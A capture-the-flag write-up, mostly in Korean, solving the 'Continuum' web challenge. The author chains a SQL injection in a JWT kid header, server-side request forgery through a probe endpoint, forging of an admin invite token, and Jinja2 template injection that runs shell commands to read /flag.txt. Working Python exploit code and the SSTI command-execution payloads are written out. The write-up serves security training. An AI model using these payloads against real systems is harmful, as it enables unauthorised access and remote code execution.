# BYPASS CTF 2026-27 Quals - [Web] Continuum

| 분야 | 점수 | 풀이 |
|---|---|---|
| Web | 250 | 2026-12-26 22:18 KST |

### Description

> Continuum keeps the lights on. Our incident console is where the on-call crew watches the upstreams and rides out the storms — operators get dashboards, and the people who actually keep Continuum *itself* running get rather more than that. That back office isn't something we advertise.
>
> We've locked it down the usual way. Find the seams, work your way inward, and prove you can reach the room where the real decisions happen.
>
> Not every door that opens is the one you want — the flag's at the end of the road, not the first thing that looks like one.

<br>

### Analysis

가입하고 로그인해보니 role은 `viewer`이고 dashboard에 operator용 API가 하나 보인다.

![viewer로 본 dashboard](img/01.png)

`/static/app.js`를 열어보니 주석에 내부 주소와 토큰 구조가 남아있다.

```js
// --- internal notes (ops) -------------------------------------------------
// Cache warmup pings the renderer worker directly during deploy:
//     GET http://orchestrator:9000/health
// Operator health-probe proxy:  POST /api/probe  {"url": "..."}
//   (runs a server-side GET against a monitored upstream and returns the body)
// Session tokens are HS256; the signing key is resolved by the token's `kid`.
```

viewer로 `/api/probe`를 호출해보니 `operator role required`로 막힌다.

서명키를 `kid`로 찾는다고 하니 SQL Injection이 가능할것 같다.

`UNION`으로 서명키가 `k`로 조회되게 하고, 같은 `k`로 서명한 operator 토큰을 만들었다.

```python
b=lambda x: base64.urlsafe_b64encode(x).rstrip(b"=").decode()
KID="x' UNION SELECT 'k'-- -"
def tok(kid,key=b"k",role="operator"):
    s=b(json.dumps({"alg":"HS256","typ":"JWT","kid":kid}).encode())+"."
    s+=b(json.dumps({"email":"lane@example.com","role":role,"exp":int(time.time())+7200}).encode())
    return s+"."+b(hmac.new(key,s.encode(),hashlib.sha256).digest())
```

이 토큰으로 `/api/probe`에 `http://orchestrator:9000/`을 넣어보니 내부 서비스의 응답이 그대로 돌아온다. 값 두 개는 가렸다.

```json
{"debug_asset":"/assets/app.js.map",
 "instance_seed":"<생략>",
 "legacy_flag":"BYPASS_CTF{0rch3str4t0r_d3c0y_n0t_th3_r34l_fl4g}",
 "note":"invite signing logic is in the debug asset. release channel is on the edge X-Release header.",
 "service":"continuum-orchestrator",
 "sign_key_part":"<생략>"}
```

`legacy_flag`가 눈에 띄지만 `d3c0y`, `n0t_th3_r34l`이라고 적힌 미끼이다.

같은 방법으로 `/assets/app.js.map`을 받아보니 초대장 서명 방법이 적혀있다.

```js
//   function deriveSecret(signKeyPart, releaseChannel, instanceSeed) {
//       return sha256(`${signKeyPart}:${releaseChannel}:${instanceSeed}`);  // hex
//   }
//
//   // invite payload is exactly: { email, role, scope, exp }
//   function buildInviteToken(payload) {
//       const canonical = canonicalJSON(payload);  // keys sorted, no whitespace
//       const secret    = deriveSecret(SIGN_KEY_PART, X_RELEASE, INSTANCE_SEED);
//       return base64url(canonical) + "." + hmacSHA256(canonical, secret);  // hex mac
//   }
//
// POST the resulting token to the edge as  /api/invite/accept  {"token": "..."}
// to upgrade a session to backoffice admin.
```

서명키를 만드는 값 세개를 모두 읽을수 있으니 admin 초대장을 직접 만들었다.

`go`는 요청을 보내고 상태, 본문, 헤더를 돌려주는 함수이고 `ck_of`는 `Set-Cookie`에서 세션만 꺼낸다.

```python
def admin():
    s,d,h=go("POST","/api/probe",{"url":"http://orchestrator:9000/"},ck=tok(KID))
    cfg=json.loads(json.loads(d)["body"])
    S=hashlib.sha256(f"{cfg['sign_key_part']}:{h['X-Release']}:{cfg['instance_seed']}".encode()).hexdigest()
    em="lane-"+secrets.token_hex(4)+"@example.com"
    p=json.dumps({"email":em,"role":"admin","scope":"backoffice","exp":int(time.time())+3000},
                 sort_keys=True,separators=(",",":"))
    s,d,h=go("POST","/api/invite/accept",{"token":b(p.encode())+"."
                 +hmac.new(S.encode(),p.encode(),hashlib.sha256).hexdigest()})
    return ck_of(h)
```

```text
{"message":"session upgraded to backoffice admin","status":"admin granted"}
```

<br>

### 삽질

admin 세션은 받았는데 쓸곳이 없다. 음?

`/backoffice`와 `/admin`은 404이고 `/dashboard`는 viewer 때와 똑같다.

받은 응답을 다시 읽어보았으나 다음 경로는 어디에도 없었다.

단서로 보이는 단어를 조합해 경로 1,682개를 확인해보았지만 모두 404였다.

운영진이 brute force는 하지 말라고 해서 경로를 무작정 넣어보는건 그만두었다.

문제 설명에 나온 단어로도 몇십개씩 만들어 넣어보았으나 역시 404였다.

<br>

### Exploit

마지막 경로는 추측으로 찾았다. 이름을 알려주는 단서는 끝까지 찾지못했다.

AI에게 자문받아둔 이름 후보 30개를 하나씩 확인해보았다.

존재하지 않는 메서드 `ZZ`로 요청하면 없는 경로는 404, 있는 경로는 405가 나온다.

```text
ZZ /api/backoffice/report/preview    404
ZZ /api/report/preview               405    Allow: POST, OPTIONS
```

`kid`로 위조한 admin 토큰은 `backoffice admin only`로 막히고 초대장으로 받은 세션만 통과한다.

필드 이름을 바꿔가며 `hello {{7*7}}`을 넣어보니 `template`에서만 계산된 값이 나왔다.

```text
{"template": "hello {{7*7}}"}    {"rendered":"hello 49"}
{"content": "hello {{7*7}}"}     {"rendered":""}
```

Jinja2 SSTI다. `os.popen`으로 `ls`를 실행해보니 `/flag.txt`가 보여 그대로 읽었다.

```python
a=admin()
def t(x):
    r=go("POST","/api/report/preview",{"template":x},a); return html.unescape(json.loads(r[1])["rendered"])
print(t("{{cycler.__init__.__globals__.os.popen('id; pwd; ls -la . /; ls -la /app /flag* /home /root 2>&1').read()}}"))
print("FLAG.TXT:",repr(t("{{cycler.__init__.__globals__.os.popen('cat /flag.txt').read()}}")))
```

![플래그가 나온 실행](img/02.png)

서버 소스도 읽어보니 `kid`는 SQL문에 그대로 이어붙고 `template`은 `render_template_string`에 그대로 들어간다.

```python
def lookup_secret(kid):
    # INTENTIONALLY VULNERABLE: kid is concatenated straight into SQL.
    c = db(); cur = c.cursor()
    q = "SELECT secret FROM signing_keys WHERE kid='%s'" % kid
    # ...

@app.post("/api/report/preview")
def report_preview():
    if not is_admin(current()):
        return jsonify(error="backoffice admin only"), 403
    d = request.get_json(force=True, silent=True) or request.form
    template = d.get("template") or ""
    try:
        out = render_template_string(template)
    # ...
```

flag is

***BYPASS_CTF{c0nt1nuum_14dd87f530c04a9c5110}***
